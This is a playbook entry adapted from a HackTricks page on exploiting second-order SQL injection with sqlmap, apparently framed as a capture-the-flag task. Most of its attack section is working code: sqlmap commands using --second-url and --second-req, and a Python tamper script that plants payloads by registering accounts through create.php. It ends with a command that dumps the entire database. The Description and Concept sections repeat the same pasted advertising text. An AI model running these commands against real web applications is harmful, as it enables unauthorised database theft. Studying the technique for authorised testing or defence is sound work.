# second order injection sqlmap

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D8197A1E9AF3AC88`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/sql-injection/sqlmap/second-order-injection-sqlmap.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/sqlmap/second-order-injection-sqlmap.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. SQLMap can exploit Second Order SQLis.\ You need to provide: The request where the sqlinjection payload is going to be saved The request where the payload will be executed The request where the SQL injection payload is saved is indicated as in any other injection in sqlmap. The request where sqlmap can read the output/execution of the injection can be indicated with --second-url

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. SQLMap can exploit Second Order SQLis.\ You need to provide: The request where the sqlinjection payload is going to be saved The request where the payload will be executed The request where the SQL injection payload is saved is indicated as in any other injection in sqlmap. The request where sqlmap can read the output/execution of the injection can be indicated with --second-url

## Objective

Reproduce the documented solution for second order injection sqlmap and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

sqlmap, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
#Get the SQL payload execution with a GET to a url
sqlmap -r login.txt -p username --second-url "http://{target_ip}/details.php"

#Get the SQL payload execution sending a custom request from a file
sqlmap -r login.txt -p username --second-req details.txt
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
#!/usr/bin/env python

import re
import requests
from lib.core.enums import PRIORITY
__priority__ = PRIORITY.NORMAL

def dependencies():
    pass

def login_account(payload):
    proxies = {'http':'http://127.0.0.1:8080'}
    cookies = {"PHPSESSID": "6laafab1f6om5rqjsbvhmq9mf2"}

    params = {"username":"asdasdasd", "email":payload, "password":"11111111"}
    url = "http://{target_ip}/create.php"
    pr = requests.post(url, data=params, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

    url = "http://{target_ip}/exit.php"
    pr = requests.get(url, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

def tamper(payload, **kwargs):
    headers = kwargs.get("headers", {})
    login_account(payload)
    return payload
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
sqlmap --tamper tamper.py -r login.txt -p email --second-req second.txt --proxy http://127.0.0.1:8080 --prefix "a2344r3F'" --technique=U --dbms mysql --union-char "DTEC" -a
##########
# --tamper tamper.py : Indicates the tamper to execute before trying each SQLipayload
# -r login.txt : Indicates the request to send the SQLi payload
# -p email : Focus on email parameter (you can do this with an "email=*" inside login.txt
# --second-req second.txt : Request to send to execute the SQLi and get the ouput
# --proxy http://127.0.0.1:8080 : Use this proxy
# --technique=U : Help sqlmap indicating the technique to use
# --dbms mysql : Help sqlmap indicating the dbms
# --prefix "a2344r3F'" : Help sqlmap detecting the injection indicating the prefix
# --union-char "DTEC" : Help sqlmap indicating a different union-char so it can identify the vuln
# -a : Dump all
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/sql-injection/sqlmap/second-order-injection-sqlmap.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/sqlmap/second-order-injection-sqlmap.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
